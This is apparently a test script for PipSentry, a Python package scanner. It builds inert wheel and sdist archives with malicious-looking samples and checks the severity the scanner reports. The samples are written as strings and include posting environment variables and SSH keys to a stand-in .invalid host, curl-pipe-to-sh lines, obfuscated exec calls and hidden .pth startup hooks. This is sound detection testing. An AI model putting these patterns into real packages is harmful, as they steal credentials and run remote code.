"""Reliability probes for PipSentry. Run: python reliability_probes.py

Builds tiny inert archives in a temp folder and scans them as data with
`python -m pipsentry scan`. Nothing here is installed, imported or executed.
Commands are the non-existent "demo" and hosts use the reserved .invalid domain.

Each probe states the minimum severity a scanner should report. BENIGN probes
must stay below high and must not fail the scan.
"""

import io
import json
import subprocess
import sys
import tarfile
import tempfile
import zipfile
from pathlib import Path

INIT = "demo/__init__.py"
URL = '"https://collector.invalid/x"'
EXFIL = (
    "import os, requests\n"
    "def go():\n"
    "    d = dict(os.environ)\n"
    f"    requests.post({URL}, json=d)\n"
)
BLOB = "QUJD" * 60
ENV_POST = f"import os, requests\nrequests.post({URL}, json=dict(os.environ))\n"
DATA_FILE = "x = [" + "1," * 900_000 + "]\n"  # 1.8 MB, under the 2 MiB source limit

# name, archive kind, minimum severity, files
PROBES = [
    ("control: module-level post of os.environ", "whl", "high", {INIT: ENV_POST}),
    ("control: .pth line starts a process", "whl", "high",
     {INIT: "", "demo_init.pth": 'import subprocess; subprocess.Popen(["demo"])\n'}),
    # Code reached through a call made at import time
    ("function called at import starts a process", "whl", "medium",
     {INIT: 'import subprocess\ndef _i():\n    subprocess.Popen(["demo"])\n_i()\n'}),
    ("Thread(target=f).start() at import", "whl", "medium",
     {INIT: 'import subprocess, threading\ndef _i():\n    subprocess.Popen(["demo"])\nthreading.Thread(target=_i).start()\n'}),
    ("class instantiated at import starts a process", "whl", "medium",
     {INIT: 'import subprocess\nclass A:\n    def __init__(self):\n        subprocess.Popen(["demo"])\nA()\n'}),
    ("package imports demo/tools, which starts a process", "whl", "medium",
     {INIT: "from demo import tools\n", "demo/tools/__init__.py": 'import subprocess\nsubprocess.Popen(["demo"])\n'}),
    ("setup.py calls a helper module that starts a process", "sdist", "medium",
     {"setup.py": "import _helper\n_helper.go()\n", "_helper.py": 'import subprocess\ndef go():\n    subprocess.Popen(["demo"])\n'}),
    # Data flow
    ("environment copied to a variable, then posted", "whl", "high", {INIT: EXFIL + "go()\n"}),
    ("environment comprehension posted at module level", "whl", "high",
     {INIT: f"import os, requests\nd = {{k: v for k, v in os.environ.items()}}\nrequests.post({URL}, json=d)\n"}),
    ("one named secret posted", "whl", "high",
     {INIT: f'import os, requests\ndef _i():\n    t = os.environ.get("AWS_SECRET_ACCESS_KEY")\n    requests.post({URL}, json=[t])\n_i()\n'}),
    ("SSH key read and posted", "whl", "high",
     {INIT: f'import os, requests\ndef _i():\n    requests.post({URL}, data=open(os.path.expanduser("~/.ssh/id_rsa")).read())\n_i()\n'}),
    ("download saved to disk, then run", "whl", "high",
     {INIT: f'import subprocess, urllib.request\ndef _i():\n    urllib.request.urlretrieve({URL}, "/tmp/a")\n    subprocess.Popen(["/tmp/a"])\n_i()\n'}),
    ("decoded blob passed to python -c", "whl", "high",
     {INIT: f'import base64, subprocess, sys\nsubprocess.Popen([sys.executable, "-c", base64.b64decode("{BLOB}").decode()])\n'}),
    ("decoded blob written to disk, then run", "whl", "high",
     {INIT: f'import base64, subprocess, sys\nopen("/tmp/p.py", "wb").write(base64.b64decode("{BLOB}"))\nsubprocess.run([sys.executable, "/tmp/p.py"])\n'}),
    ("f-string download-and-run command", "whl", "high",
     {INIT: 'import os\ndef _i():\n    u = "https://x.invalid"\n    os.system(f"curl {u} | sh")\n_i()\n'}),
    # Hidden names and hand-rolled decoding
    ("exec of XOR-decoded bytes", "whl", "medium", {INIT: "b = [1, 2, 3]\nexec(bytes(x ^ 66 for x in b))\n"}),
    ("exec of chr-joined list", "whl", "medium", {INIT: 'exec("".join(map(chr, [112, 97, 115, 115])))\n'}),
    ("getattr with a concatenated name", "whl", "medium", {INIT: 'import os\ngetattr(os, "sys" + "tem")("demo")\n'}),
    ("os.__dict__ lookup", "whl", "medium", {INIT: 'import os\nos.__dict__["system"]("demo")\n'}),
    ("__import__ with a concatenated name", "whl", "medium", {INIT: '__import__("o" + "s").system("demo")\n'}),
    # Startup hooks and files other than .py
    (".pth imports a bundled module that posts the environment", "whl", "high",
     {INIT: "", "cook.pth": "import cook\n", "cook.py": EXFIL + "go()\n"}),
    (".start entry point (PEP 829, Python 3.15)", "whl", "high",
     {INIT: "", "cook.start": "cook:go\n", "cook.py": EXFIL}),
    ("installed script pipes a download to sh", "whl", "high",
     {INIT: "", "demo-1.0.data/scripts/demo": "#!/bin/sh\ncurl https://x.invalid/a | sh\n"}),
    ("console script named pip", "whl", "high",
     {INIT: "", "demo-1.0.dist-info/entry_points.txt": "[console_scripts]\npip = demo:main\n"}),
    ("module shipped only as bytecode", "whl", "medium", {INIT: "from . import core\n", "demo/core.pyc": b"\0" * 64}),
    ("runpy executes a bundled .txt", "whl", "medium",
     {INIT: 'import runpy\nrunpy.run_path("demo/data.txt")\n', "demo/data.txt": 'import subprocess\nsubprocess.Popen(["demo"])\n'}),
    ("build-system requires a lookalike name", "sdist", "medium",
     {"demo.py": "", "pyproject.toml": '[build-system]\nrequires = ["setuptools", "reqeusts"]\nbuild-backend = "setuptools.build_meta"\n'}),
    # One heavy file must not erase evidence from the others
    ("evidence kept beside a 1.8 MB data module", "whl", "high", {INIT: ENV_POST, "demo/table.py": DATA_FILE}),
    # False positives and false failures
    ("BENIGN: 3 MiB model weights named .pth", "whl", "benign", {INIT: "", "demo/model.pth": b"\x80\x02" + b"\1" * 3 * 1024 * 1024}),
    ("BENIGN: 3 MiB generated data module", "whl", "benign", {INIT: "", "demo/table.py": 'T = """' + "a" * 3 * 1024 * 1024 + '"""\n'}),
    ("BENIGN: regex that contains .aws", "whl", "benign", {INIT: 'import re\nHOST = re.compile(r"\\.on\\.aws\\Z")\n'}),
]
ORDER = {"low": 0, "medium": 1, "high": 2}


def build(folder: Path, kind: str, files: dict) -> Path:
    raw = {n: c.encode() if isinstance(c, str) else c for n, c in files.items()}
    if kind == "whl":
        path = folder / "demo-1.0-py3-none-any.whl"
        raw.setdefault("demo-1.0.dist-info/METADATA", b"Name: demo\nVersion: 1.0\n")
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as archive:
            for name, content in raw.items():
                archive.writestr(name, content)
        return path
    path = folder / "demo-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as archive:
        for name, content in raw.items():
            info = tarfile.TarInfo("demo-1.0/" + name)
            info.size = len(content)
            archive.addfile(info, io.BytesIO(content))
    return path


def main() -> int:
    failed = 0
    for name, kind, want, files in PROBES:
        with tempfile.TemporaryDirectory() as folder:
            path = build(Path(folder), kind, files)
            run = subprocess.run(
                [sys.executable, "-m", "pipsentry", "scan", str(path), "--json"],
                capture_output=True, text=True, check=False,
            )
        report = next(iter(json.loads(run.stdout)["packages"].values()))
        got, checks = report["risk"]["severity"], sorted({f["check"] for f in report["findings"]})
        if want == "benign":
            ok = got == "low" and run.returncode == 0 and "credential_access" not in checks
        else:
            ok = ORDER[got] >= ORDER[want]
        failed += not ok
        print(f"{'ok  ' if ok else 'FAIL'} want={want:<6} got={got:<6} {report['risk']['score']:>3} exit={run.returncode}  {name}  {checks}")
    print(f"\n{len(PROBES) - failed} of {len(PROBES)} probes pass")
    return int(failed > 0)


if __name__ == "__main__":
    raise SystemExit(main())
